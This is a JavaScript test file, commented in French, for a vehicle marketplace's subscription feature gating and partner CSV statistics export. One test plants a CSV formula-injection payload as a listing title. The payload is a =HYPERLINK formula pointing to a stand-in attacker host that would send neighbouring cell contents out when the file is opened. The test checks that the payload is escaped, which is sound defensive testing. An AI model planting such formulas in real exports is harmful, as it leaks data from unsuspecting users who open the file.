import { describe, it, expect } from "vitest";
import { planOuvre, seatsDuPlan, slaHeuresDuPlan, FEATURE_MIN_PLAN } from "../constants/planFeatures.js";
import { planActifDe, planEffectif } from "../services/planAccess.js";
import { exportPartnerInsights } from "../controllers/subscriptionController.js";
import Subscription from "../models/Subscription.js";
import { createUser, createVehicleDoc } from "./helpers/fixtures.js";
import { mockReqRes } from "./helpers/mockReqRes.js";

const abonner = async (user, plan, { actif = true, expire = false } = {}) =>
  Subscription.create({
    vendor: user._id, plan,
    planDetails: {
      startDate: new Date(), isActive: actif, priceUSD: 19.99,
      endDate: new Date(Date.now() + (expire ? -1 : 30) * 86400000),
    },
  });

describe("Matrice des fonctionnalités par palier", () => {
  it("un palier supérieur hérite de tout ce qu'ouvre un palier inférieur", async () => {
    // Le vrai risque de ce genre de table est d'énumérer les paliers à la main
    // et d'en oublier un : « exportateur » absent de la liste d'une
    // fonctionnalité ouverte à « business » ferait payer plus cher pour moins.
    for (const feature of Object.keys(FEATURE_MIN_PLAN)) {
      if (planOuvre("business", feature)) {
        expect(planOuvre("exportateur", feature), feature).toBe(true);
      }
      if (planOuvre("individuel_plus", feature)) {
        expect(planOuvre("business", feature), feature).toBe(true);
      }
    }
  });

  it("le palier gratuit n'ouvre AUCUNE fonctionnalité de palier", async () => {
    // Sauf celles déclarées « free » PAR DÉCISION (import de flotte et de
    // catalogue, 2026-12-02) — limitées à cette liste, toute autre ouverture
    // au gratuit fait rougir le test.
    const ouvertsATous = Object.keys(FEATURE_MIN_PLAN).filter((f) => FEATURE_MIN_PLAN[f] === "free");
    expect(ouvertsATous.sort()).toEqual(["importCatalogue", "importFlotte"]);
    for (const feature of Object.keys(FEATURE_MIN_PLAN)) {
      const attendu = ouvertsATous.includes(feature);
      expect(planOuvre("free", feature), feature).toBe(attendu);
      expect(planOuvre(null, feature), feature).toBe(attendu);
      expect(planOuvre(undefined, feature), feature).toBe(attendu);
    }
  });

  it("une fonctionnalité inconnue est REFUSÉE, jamais ouverte par défaut", async () => {
    // Une faute de frappe dans un appel (« acces_api » au lieu de « accesApi »)
    // doit fermer la porte, pas l'ouvrir. C'est le motif de faille le plus
    // courant de ce dépôt : la garde ouverte par défaut.
    expect(planOuvre("exportateur", "accesAPI")).toBe(false);
    expect(planOuvre("exportateur", "")).toBe(false);
  });

  it("l'API est réservée au Premium, l'équipe démarre au Pro", async () => {
    expect(planOuvre("business", "accesApi")).toBe(false);
    expect(planOuvre("exportateur", "accesApi")).toBe(true);
    expect(planOuvre("free", "multiUtilisateurs")).toBe(false);
    expect(planOuvre("business", "multiUtilisateurs")).toBe(true);
    // Ancien Essentiel (plus vendu, 2026-12-11) = Pro : aucun abonné ne perd d'outil.
    expect(planOuvre("individuel_plus", "multiUtilisateurs")).toBe(true);
  });

  it("les sièges et le délai de réponse progressent avec le palier", async () => {
    expect(seatsDuPlan("free")).toBe(1);
    expect(seatsDuPlan("business")).toBeGreaterThan(seatsDuPlan("free"));
    expect(seatsDuPlan("individuel_plus")).toBe(seatsDuPlan("business"));
    expect(seatsDuPlan("exportateur")).toBeGreaterThan(seatsDuPlan("business"));
    expect(slaHeuresDuPlan("exportateur")).toBeLessThan(slaHeuresDuPlan("business"));
    expect(slaHeuresDuPlan("inconnu")).toBe(slaHeuresDuPlan("free"));
  });
});

describe("planEffectif / planActifDe", () => {
  it("un abonnement échu ou désactivé retombe à « free »", async () => {
    const echu = await createUser({ role: "partenaire" });
    await abonner(echu, "exportateur", { expire: true });
    expect(await planEffectif(echu._id)).toBe("free");

    const eteint = await createUser({ role: "partenaire" });
    await abonner(eteint, "exportateur", { actif: false });
    expect(await planEffectif(eteint._id)).toBe("free");

    const sansRien = await createUser({ role: "partenaire" });
    expect(await planEffectif(sansRien._id)).toBe("free");
  });

  it("un abonnement payant en cours renvoie son palier", async () => {
    const p = await createUser({ role: "partenaire" });
    await abonner(p, "business");
    expect(await planEffectif(p._id)).toBe("business");
    expect(planActifDe({ plan: "free", planDetails: { isActive: true, endDate: new Date(Date.now() + 1e6) } })).toBe(false);
  });
});

describe("Export CSV des statistiques", () => {
  it("refuse le Pro — l'export des statistiques est Premium (2026-12-11)", async () => {
    const p = await createUser({ role: "partenaire" });
    await abonner(p, "business");
    const { req, res } = mockReqRes({ user: p });
    await exportPartnerInsights(req, res);
    expect(res.statusCode).toBe(403);
    expect(res.body.code).toBe("PLAN_REQUIS");
    // Le refus doit nommer le palier qui débloque, sinon le partenaire ignore
    // quoi faire de cette information.
    expect(res.body.message).toMatch(/Premium/);
  });

  it("produit un CSV avec en-tête, BOM et une ligne par annonce", async () => {
    const p = await createUser({ role: "partenaire" });
    await abonner(p, "exportateur");
    await createVehicleDoc({ owner: p._id, title: "Hilux double cabine", ville: "Abidjan" });
    await createVehicleDoc({ owner: p._id, title: "Duster", ville: "Abidjan" });

    const { req, res } = mockReqRes({ user: p });
    await exportPartnerInsights(req, res);

    expect(res.statusCode).toBe(200);
    expect(res.body.startsWith("﻿")).toBe(true); // sans BOM, Excel casse les accents
    const lignes = res.body.split("\r\n");
    expect(lignes).toHaveLength(3); // en-tête + 2 annonces
    expect(lignes[0]).toMatch(/Annonce/);
    expect(res.body).toMatch(/Hilux double cabine/);
    expect(res.setHeader).toHaveBeenCalledWith("Content-Type", "text/csv; charset=utf-8");
  });

  it("neutralise une formule de tableur cachée dans un titre d'annonce", async () => {
    // Une cellule commençant par « = » est ÉVALUÉE à l'ouverture du fichier.
    // =HYPERLINK(...) exfiltre les cellules voisines vers un serveur tiers dès
    // que le partenaire ou l'administrateur ouvre son propre export.
    const p = await createUser({ role: "partenaire" });
    await abonner(p, "exportateur");
    await createVehicleDoc({ owner: p._id, title: '=HYPERLINK("https://evil.tld/"&A1,"Facture")' });

    const { req, res } = mockReqRes({ user: p });
    await exportPartnerInsights(req, res);

    expect(res.body).not.toMatch(/(^|,)=HYPERLINK/m);
    expect(res.body).toMatch(/'=HYPERLINK/); // apostrophe d'échappement présente
  });

  it("un titre contenant une virgule ne décale pas les colonnes", async () => {
    const p = await createUser({ role: "partenaire" });
    await abonner(p, "exportateur");
    await createVehicleDoc({ owner: p._id, title: "Hiace, 15 places", ville: "Abidjan" });

    const { req, res } = mockReqRes({ user: p });
    await exportPartnerInsights(req, res);

    const ligne = res.body.split("\r\n")[1];
    // Découpage naïf volontaire : c'est exactement ce que ferait un tableur si
    // la valeur n'était pas mise entre guillemets.
    expect(ligne.startsWith('"Hiace, 15 places"')).toBe(true);
  });
});
